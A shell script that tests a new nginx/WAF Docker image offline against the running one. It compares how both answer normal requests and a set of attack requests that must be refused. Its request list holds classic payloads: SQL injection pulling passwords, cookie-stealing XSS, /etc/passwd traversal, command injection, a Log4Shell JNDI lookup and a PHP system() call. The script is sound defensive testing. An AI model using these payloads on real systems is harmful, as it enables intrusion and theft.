#!/bin/sh
# ─────────────────────────────────────────────────────────────
# Trial run of a new nginx/WAF image before it replaces the running one (deploy.sh --waf and --pull)
#
#   sudo sh ./waf-trial.sh IMAGE     → exit 0: may be used (last line "TRIAL ok <seconds until ready>")
#                                      1: must not be used · 2: the trial itself was not possible
#
# IMAGE starts beside the running nginx, with the same settings and a copy of the data, without any network. Instead of
# the applications a small answer inside the same nginx replies, so no request leaves the container. Checked are
#   1. nginx starts and accepts the configuration
#   2. a page of its own with the full rule set at its normal strictness: every attack below → 403, every normal request → 200
#   3. every site: the same requests against the image that runs now and the new one. What was refused must still be
#      refused, what came through must still come through – so sites with a WAF in "detect" or with
#      exceptions are judged by how they behave today. A site behind the sign-in is asked twice: signed in (the small answer
#      also stands in for the sign-in service, which is never asked) and without, which must stay closed.
# Nothing of the running stack is changed; the copy is deleted at the end.
# ─────────────────────────────────────────────────────────────
set -eu
umask 077
IMAGE="${1:-}"
LIVE=cordon-nginx
NAME=cordon-trial
WAIT=${CORDON_TRIAL_WAIT:-150}   # seconds a start may take (slow disks)
[ -n "$IMAGE" ] || { echo "Which image?  sudo sh ./waf-trial.sh IMAGE" >&2; exit 2; }
cant() { echo "Trial run not possible: $1" >&2; exit 2; }
bad() { echo "Trial run failed: $1"; exit 1; }

docker image inspect "$IMAGE" >/dev/null 2>&1 || cant "image $IMAGE is not here"
OLD=$(docker inspect -f '{{.Image}}' "$LIVE" 2>/dev/null) || cant "$LIVE does not exist yet"
docker image inspect "$OLD" >/dev/null 2>&1 || cant "the image of $LIVE is gone"

# copies of a trial that was killed (they hold keys); only one runs at a time (lock of deploy.sh)
for d in /tmp/cordon-trial.??????; do if [ -d "$d" ] && [ ! -L "$d" ] && [ -O "$d" ]; then rm -rf "${d:?}/"; fi; done
T=$(mktemp -d /tmp/cordon-trial.XXXXXX)
cleanup() { docker rm -f "$NAME" >/dev/null 2>&1 || true; rm -rf "${T:?}/"; }
trap cleanup EXIT
trap 'exit 130' INT TERM HUP
docker rm -f "$NAME" >/dev/null 2>&1 || true

# ── settings of the running container: its variables (without those of its image) and its mounts ──
docker image inspect -f '{{range .Config.Env}}{{println .}}{{end}}' "$OLD" | grep . > "$T/env.image" || true
docker inspect -f '{{range .Config.Env}}{{println .}}{{end}}' "$LIVE" | grep . | grep -vxFf "$T/env.image" > "$T/env" || true
docker inspect -f '{{range .Mounts}}{{if eq .Type "bind"}}{{.Destination}}|{{.Source}}{{println}}{{end}}{{end}}' "$LIVE" | grep . > "$T/mounts" || cant "no settings found"

# the page of its own (full rules; the limits of the server's settings do not count here: set in phase 2, after the setup of the
# rule set and before it adds up the points; additional methods allowed like a site can do, see METHODS_ID in
# monitor/control/sites.mjs) and the answer in place of the applications
cat > "$T/trial.conf" <<'CONF'
server {
    listen 127.0.0.1:8099;
    modsecurity off;
    access_log off;
    # the sign-in service: only the cookie of the requests below is a session
    location = /api/authz/auth-request {
        if ($cookie_cordon_login = trial) { return 200 "ok\n"; }
        return 401;
    }
    location / { return 200 "ok\n"; }
}
server {
    listen 127.0.0.1:8098;
    server_name trial.example;
    access_log off;
    modsecurity on;
    modsecurity_rules 'SecRuleEngine On
      SecAction "id:9999001,phase:2,pass,nolog,setvar:tx.inbound_anomaly_score_threshold=5,setvar:tx.blocking_paranoia_level=1"
      SecRule REQUEST_METHOD "@rx ^(?:PUT|PATCH|DELETE)$" "id:9999002,phase:1,pass,nolog,t:none,ctl:ruleRemoveById=911100"';
    location / { proxy_pass http://127.0.0.1:8099; }
}
CONF
# Without a network Docker hands the container the resolv.conf of the host. The image reads it with "cut" at the first space
# and takes a line with a tab for a server called "nameserver" – nginx then refuses to start (Synology writes tabs). So it gets
# the line the running nginx has: Docker's own resolver. Nothing asks it here.
echo 'nameserver 127.0.0.11' > "$T/resolv.conf"
chmod 644 "$T/trial.conf" "$T/resolv.conf"

# fresh_copy DIR → a copy of everything the container may write to or that names an application; DIR.args = its mounts
fresh_copy() {
  mkdir "$1"; : > "$1.args"
  while IFS='|' read -r dest src; do
    case "$dest" in
      /var/log/nginx)
        mkdir "$1/logs"; chown 101:101 "$1/logs"; chmod 755 "$1/logs"; echo "$1/logs:$dest" >> "$1.args" ;;
      /etc/nginx/certs|/etc/nginx/geo|/etc/nginx/blocklist|/etc/nginx/control|/etc/nginx/ingest|/etc/nginx/sitecerts|/opt/cordon-fallback|/opt/cordon-ingest/*)
        n=$(printf '%s' "$dest" | tr '/' '_')
        size=$(du -sk "$src" 2>/dev/null | cut -f1)
        [ "${size:-0}" -le 204800 ] || cant "$src is larger than 200 MB"
        cp -a "$src" "$1/$n" || cant "$src could not be copied"
        echo "$1/$n:$dest" >> "$1.args" ;;
      # the sockets of the sign-in service and of the dashboard: a trial must not ask them
      /run/cordon-login|/run/cordon-dashboard) ;;
      *) echo "$src:$dest:ro" >> "$1.args" ;;
    esac
  done < "$T/mounts"
  # the applications: answered inside the container (only regular files, links are left alone)
  find "$1" -type f \( -name '*.conf' -o -name '*.template' \) -exec sed -i -e 's#^\([[:space:]]*set \$app_up \)http://[^;]*;#\1http://127.0.0.1:8099;#' \
    -e 's#^\([[:space:]]*set \$cordon_login_up \)http://[^;]*;#\1http://127.0.0.1:8099/api/authz/auth-request;#' {} +
  # A NAS grants the rights with access lists of its own (Synology ACLs). A copy in /tmp has only the plain mode, which can lock
  # nginx out ("Permission denied"). The copies are for the trial alone and lie in a folder only root can open.
  chmod -R a+rwX "$1" || cant "the rights of the copies could not be set"
}

# name of each site: the first one of its file; without rendered sites the first name of DOMAIN
hosts() {
  for f in "$1/_etc_nginx_control/sites/"*.conf; do
    if [ -f "$f" ] && [ ! -L "$f" ]; then sed -n 's/^[[:space:]]*server_name[[:space:]]\{1,\}\([a-z0-9.-]\{1,253\}\)[ ;].*/\1/p' "$f" | grep '[a-z]' | head -n 1 || true; fi
  done | sort -u > "$T/hosts"
  [ -s "$T/hosts" ] || sed -n 's/^DOMAIN=\([a-z0-9.-]*\).*/\1/p' "$T/env" | grep . > "$T/hosts" || true
}

# runs inside the container: "<page> <kind> <name> <status>" per request
cat > "$T/requests.sh" <<'REQ'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0 Safari/537.36'
S=cordon_login=trial
req() { # kind name path curl-options…
  k=$1 n=$2 u=$3; shift 3
  if [ "$P" = - ]; then u=http://127.0.0.1:8098$u; set -- -H 'Host: trial.example' "$@"; else u=https://$P$u; set -- --resolve "$P:443:127.0.0.1" "$@"; fi
  echo "$P $k $n $(curl -sk -o /dev/null -m 10 -A "$UA" -H 'Accept: text/html,*/*' -b "$S" -w '%{http_code}' "$@" "$u")"
}
for P in - $HOSTS; do
  S=''; req closed start /; req closed post /contact -d 'name=Anna'; S=cordon_login=trial
  req normal start /
  req normal search '/search?q=red+shoes+size+42&page=2'
  req normal form /contact -d 'name=Anna+Berg&city=Oslo&note=Thank+you'
  req normal json /items -H 'Content-Type: application/json' -d '{"title":"Spring sale","count":3}'
  for m in PUT PATCH DELETE; do req normal "method-$m" /items/1 -X "$m" -H 'Content-Type: application/json' -d '{"title":"Spring sale"}'; done
  # a method no installation allows (ALLOWED_METHODS may have been widened in docker-compose.override.yml)
  req attack method-other /items/1 -X CORDONTRIAL
  req attack sql-injection-put /items/1 -X PUT -d 'id=1%27%20UNION%20SELECT%20name,password%20FROM%20users--%20'
  req attack sql-injection '/?id=1%27%20UNION%20SELECT%20name,password%20FROM%20users--%20'
  req attack script '/?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E'
  req attack file-access '/?file=../../../../etc/passwd'
  req attack command '/?c=;cat%20/etc/passwd'
  req attack log4j / -H 'X-Api-Version: ${jndi:ldap://198.51.100.1/a}'
  req attack php '/?x=%3C?php%20system(%27id%27);?%3E'
  req attack sql-injection-form /contact -d 'user=1%27%20UNION%20SELECT%20name,password%20FROM%20users--%20'
done
REQ

# run IMAGE WHICH → starts it on a fresh copy, answers in $T/WHICH.txt; READY = seconds until it answered
READY=0
run() {
  img=$1; dir=$T/$2; out=$T/$2.txt
  fresh_copy "$dir"
  hosts "$dir"
  set -- docker run -d --name "$NAME" --network none --cap-drop ALL --cap-add NET_BIND_SERVICE --pids-limit 512 --env-file "$T/env" \
    -v "$T/trial.conf:/etc/nginx/conf.d/zzz-trial.conf:ro" -v "$T/resolv.conf:/etc/resolv.conf:ro"
  while IFS= read -r m; do set -- "$@" -v "$m"; done < "$dir.args"
  "$@" "$img" >/dev/null || return 1
  t0=$(date +%s)
  while :; do
    READY=$(($(date +%s) - t0))
    docker exec "$NAME" wget -qO- http://127.0.0.1/nginx-health >/dev/null 2>&1 && break
    if [ "$(docker inspect -f '{{.State.Running}}' "$NAME" 2>/dev/null)" != true ] || [ "$READY" -ge "$WAIT" ]; then
      docker logs --tail 15 "$NAME" 2>&1 | tr -cd '\n\40-\176' | cut -c1-300
      docker rm -f "$NAME" >/dev/null 2>&1; return 1
    fi
    sleep 1
  done
  if ! docker exec "$NAME" nginx -t -q >/dev/null 2>&1; then docker exec "$NAME" nginx -t 2>&1 | tail -n 3; docker rm -f "$NAME" >/dev/null 2>&1; return 1; fi
  docker exec -i -e HOSTS="$(tr '\n' ' ' < "$T/hosts")" "$NAME" sh -s < "$T/requests.sh" > "$out" || true
  docker rm -f "$NAME" >/dev/null 2>&1 || true
}

run "$OLD" before || cant "the image in use does not start in the trial either"
run "$IMAGE" after || bad "nginx does not start with the new image"

N=$(grep -c . "$T/before.txt" || true)
[ "$N" -ge 13 ] || cant "the requests could not be sent"
[ "$(grep -c . "$T/after.txt" || true)" = "$N" ] || bad "not every request was answered"
# no answer at all (a busy server) is no verdict on the rules
awk 'NR == FNR { was[$1 " " $2 " " $3] = $4; next } $4 == "000" && ($1 == "-" || was[$1 " " $2 " " $3] != "000") { bad = 1 } END { exit bad }' "$T/before.txt" "$T/after.txt" \
  || cant "some requests got no answer"
WRONG=$(awk '
  NR == FNR { was[$1 " " $2 " " $3] = $4; next }
  { old = was[$1 " " $2 " " $3]; where = $1 == "-" ? "full rules" : $1
    # without a session: exactly as before (a page behind the sign-in must not open)
    if ($2 == "closed") { if ($1 != "-" && $4 != old) print "  " where ": without a sign-in, " $3 " answered with " $4 " instead of " old; next }
    if ($1 == "-") { if ($4 != ($2 == "attack" ? 403 : 200)) print "  " where ": " $2 " " $3 " answered with " $4; next }
    if ($2 == "attack" && old == 403 && $4 != 403) print "  " where ": attack " $3 " is no longer refused (" $4 ")"
    if ($2 == "normal" && $4 != old) print "  " where ": normal request " $3 " answered with " $4 " instead of " old
  }' "$T/before.txt" "$T/after.txt")
if [ -n "$WRONG" ]; then printf '%s\n' "$WRONG" | head -n 20; bad "the new rules behave differently"; fi
[ -z "${CORDON_TRIAL_SHOW:-}" ] || cat "$T/after.txt"
echo "Trial run passed: $(awk '$2 == "attack" && $4 == 403' "$T/after.txt" | grep -c .) attacks refused, $(awk '$2 == "normal"' "$T/after.txt" | grep -c .) normal requests as before, $(grep -c . "$T/hosts" || true) site(s)."
echo "TRIAL ok $READY"
